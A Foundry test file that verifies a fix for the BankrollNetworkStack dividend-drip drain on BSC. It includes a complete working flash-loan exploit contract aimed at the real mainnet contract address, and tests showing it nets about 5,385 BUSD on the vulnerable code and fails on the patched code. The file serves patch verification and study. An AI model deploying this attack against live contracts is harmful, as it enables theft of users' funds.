// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.15;

import "forge-std/Test.sol";

// Patch verification for the BankrollNetworkStack (BSC, June 2025) dividend-drip drain.
//
// The fix (patch/fix.diff): distribute() clamps the time-based drip to the pool it is
// drawn from: `if (profit > dividendBalance_) profit = dividendBalance_;`. The vulnerable
// contract had been idle for ~266 days, so `share * (now - lastPayout)` came to ~5.3x
// the whole dividendBalance_; safeSub() floored the pool at 0 but profitPerShare_ was
// still raised by the full, unbacked amount.
//
// The patched runtime in patch/runtime/<address>.hex is the patched source
// (patch/src/BankrollNetworkStack.sol) compiled with the on-chain contract's exact
// compiler settings; it is built by crypto-training's scripts/build-poc-patch.mjs and is
// the same code the EVM Playground runs in "Patched" mode.
//
// Run: _shared/run_poc.sh 2025-06-BankrollStack_exp --match-path test/BankrollStack_patch.sol -vv

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
    function transfer(address, uint256) external returns (bool);
}

interface IPancakeV3PoolFlash {
    function flash(address recipient, uint256 amount0, uint256 amount1, bytes calldata data) external;
}

interface IBankrollStackFull {
    function buy(uint256 tokenAmount) external returns (uint256);
    function sell(uint256 tokenAmount) external;
    function withdraw() external;
    function myTokens() external view returns (uint256);
    function dividendsOf(address) external view returns (uint256);
    function totalSupply() external view returns (uint256);
    function dividendBalance_() external view returns (uint256);
    function donatePool(uint256 amount) external returns (uint256);
}

address constant BUSD = 0xe9e7CEA3DedcA5984780Bafc599bD69ADd087D56;
address constant PANCAKE_V3_POOL = 0x4f3126d5DE26413AbDCF6948943FB9D0847d9818;
address constant BANKROLL_STACK = 0x16d0a151297a0393915239373897bCc955882110;

/// The attack from test/BankrollStack_exp.sol (testExploit + pancakeV3FlashCallback),
/// moved into its own contract so it can run against both versions.
contract BankrollStackAttacker {
    uint256 constant flashAmount = 28300000000000000000000;

    function run() external {
        IPancakeV3PoolFlash(PANCAKE_V3_POOL).flash(address(this), 0, flashAmount, "0x00");
    }

    function pancakeV3FlashCallback(uint256, uint256, bytes calldata) external {
        uint256 buyAmount = IERC20Min(BUSD).balanceOf(address(this));
        uint256 repayAmount = 28302830000000000000000;

        IERC20Min(BUSD).approve(BANKROLL_STACK, type(uint256).max);

        IBankrollStackFull(BANKROLL_STACK).buy(buyAmount);
        uint256 myTokens = IBankrollStackFull(BANKROLL_STACK).myTokens();
        IBankrollStackFull(BANKROLL_STACK).sell(myTokens);
        IBankrollStackFull(BANKROLL_STACK).withdraw();
        IERC20Min(BUSD).transfer(PANCAKE_V3_POOL, repayAmount);
    }
}

contract BankrollStackPatchTest is Test {
    IBankrollStackFull constant STACK = IBankrollStackFull(BANKROLL_STACK);
    IERC20Min constant busd = IERC20Min(BUSD);
    string constant PATCHED_RUNTIME = "patch/runtime/0x16d0a151297a0393915239373897bcc955882110.hex";

    // BankrollNetworkStack storage (see `forge inspect`-equivalent layout of the verified source):
    // slot 4 = tokenSupply_, slot 5 = profitPerShare_ (both private)
    bytes32 constant SLOT_PROFIT_PER_SHARE = bytes32(uint256(5));
    uint256 constant MAGNITUDE = 2 ** 64;

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8546", 51698204 - 1);
        vm.label(BANKROLL_STACK, "BankrollNetworkStack");
        vm.label(BUSD, "BUSD");
        vm.label(PANCAKE_V3_POOL, "PancakeV3Pool");
    }

    function _applyPatch() internal {
        vm.etch(BANKROLL_STACK, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    function _deployAttacker() internal returns (BankrollStackAttacker) {
        return new BankrollStackAttacker{salt: bytes32(uint256(0xB4B4))}();
    }

    function _pps() internal view returns (uint256) {
        return uint256(vm.load(BANKROLL_STACK, SLOT_PROFIT_PER_SHARE));
    }

    /// Control: on the original code the same flash-loan attack nets ~5,385.8 BUSD.
    function test_vulnerable_exploitDrainsStack() public {
        BankrollStackAttacker attacker = _deployAttacker();
        uint256 stackBefore = busd.balanceOf(BANKROLL_STACK);
        attacker.run();
        uint256 profit = busd.balanceOf(address(attacker));
        emit log_named_decimal_uint("vulnerable: attacker profit (BUSD)", profit, 18);
        emit log_named_decimal_uint("vulnerable: stack BUSD before", stackBefore, 18);
        emit log_named_decimal_uint("vulnerable: stack BUSD after", busd.balanceOf(BANKROLL_STACK), 18);
        assertEq(profit, 5385806481875051588537, "attacker nets 5,385.806 BUSD");
        assertEq(stackBefore - busd.balanceOf(BANKROLL_STACK), profit + 2.83 ether, "stack pays profit + flash fee");
    }

    /// Patched: the same attack cannot repay its flash loan and reverts; the stack keeps its BUSD.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        BankrollStackAttacker attacker = _deployAttacker();
        uint256 stackBefore = busd.balanceOf(BANKROLL_STACK);
        uint256 poolBefore = busd.balanceOf(PANCAKE_V3_POOL);

        vm.expectRevert(bytes("BEP20: transfer amount exceeds balance"));
        attacker.run();

        emit log_named_decimal_uint("patched: stack BUSD after", busd.balanceOf(BANKROLL_STACK), 18);
        assertEq(busd.balanceOf(BANKROLL_STACK), stackBefore, "stack keeps all its BUSD");
        assertEq(busd.balanceOf(PANCAKE_V3_POOL), poolBefore, "flash pool untouched");
        assertEq(busd.balanceOf(address(attacker)), 0, "attacker gains nothing");
    }

    /// Patched, without the flash loan: the same buy -> sell -> withdraw round trip with
    /// 28,300 BUSD of the attacker's own money. The drip credited by the buy is at most the
    /// pool, so the round trip returns less than it cost.
    function test_patched_roundTripCannotExceedPool() public {
        _applyPatch();
        address eve = makeAddr("eve");
        deal(BUSD, eve, 28_300 ether);

        uint256 stackBefore = busd.balanceOf(BANKROLL_STACK);
        uint256 ppsBefore = _pps();
        uint256 poolBefore = STACK.dividendBalance_();

        vm.startPrank(eve);
        busd.approve(BANKROLL_STACK, type(uint256).max);
        STACK.buy(28_300 ether);
        // drip credited to all holders by the buy's distribute()
        uint256 credited = (_pps() - ppsBefore) * STACK.totalSupply() / MAGNITUDE;
        // the pool the drip is drawn from: what was there plus 80% of eve's 2,830 BUSD fee
        uint256 poolAtDrip = poolBefore + 2_264 ether;
        uint256 poolAfterBuy = STACK.dividendBalance_();
        STACK.sell(STACK.myTokens());
        STACK.withdraw();
        vm.stopPrank();

        uint256 back = busd.balanceOf(eve);
        emit log_named_decimal_uint("patched: pool before buy (BUSD)", poolBefore, 18);
        emit log_named_decimal_uint("patched: drip credited by the buy", credited, 18);
        emit log_named_decimal_uint("patched: eve gets back for 28,300", back, 18);
        assertLe(credited, poolAtDrip, "drip never exceeds the pool");
        assertEq(poolAfterBuy, 0, "the stale drip releases the whole pool, no more");
        assertLt(back, 28_300 ether, "round trip loses money");
        assertGe(busd.balanceOf(BANKROLL_STACK), stackBefore, "stack is not drained");
    }

    /// Patched: the normal drip still works. Alice buys (which releases the stale pool), a
    /// donor refills the pool with 5,000 BUSD, Alice holds through a day, Bob's buy runs
    /// distribute(), which pays holders 2% of the pool for that day; Alice withdraws it.
    function test_patched_dailyDripStillPaysHolders() public {
        _applyPatch();
        address alice = makeAddr("alice");
        address bob = makeAddr("bob");
        deal(BUSD, alice, 10_000 ether);
        deal(BUSD, bob, 1_000 ether);
        address donor = makeAddr("donor");
        deal(BUSD, donor, 5_000 ether);

        vm.startPrank(alice);
        busd.approve(BANKROLL_STACK, type(uint256).max);
        STACK.buy(10_000 ether); // also releases the stale pool (capped) to the existing holders
        vm.stopPrank();
        assertEq(STACK.dividendBalance_(), 0, "stale pool released (capped)");

        vm.startPrank(donor);
        busd.approve(BANKROLL_STACK, type(uint256).max);
        STACK.donatePool(5_000 ether);
        vm.stopPrank();

        uint256 pool = STACK.dividendBalance_(); // the 5,000 BUSD donation
        uint256 aliceDivBefore = STACK.dividendsOf(alice);
        uint256 supply = STACK.totalSupply();
        uint256 aliceTokens = 9_000 ether;

        vm.warp(block.timestamp + 1 days);
        vm.startPrank(bob);
        busd.approve(BANKROLL_STACK, type(uint256).max);
        STACK.buy(1_000 ether);
        vm.stopPrank();

        uint256 drip = (pool + 80 ether) * 2 / 100 / 1 days * 1 days; // 2%/day of the pool incl. Bob's fee
        uint256 aliceGain = STACK.dividendsOf(alice) - aliceDivBefore;
        emit log_named_decimal_uint("patched: pool before the day", pool, 18);
        emit log_named_decimal_uint("patched: one-day drip", drip, 18);
        emit log_named_decimal_uint("patched: alice's share of it", aliceGain, 18);
        // Bob's tokens join the supply before distribute(), as in the original code.
        uint256 expected = drip * aliceTokens / (supply + 900 ether);
        assertApproxEqAbs(aliceGain, expected, 1e6, "alice gets her pro-rata share of the drip");
        assertEq(STACK.dividendBalance_(), pool + 80 ether - drip, "pool loses exactly the drip");

        uint256 owed = STACK.dividendsOf(alice);
        vm.prank(alice);
        STACK.withdraw();
        assertEq(busd.balanceOf(alice), owed, "withdraw pays the dividends");
    }
}
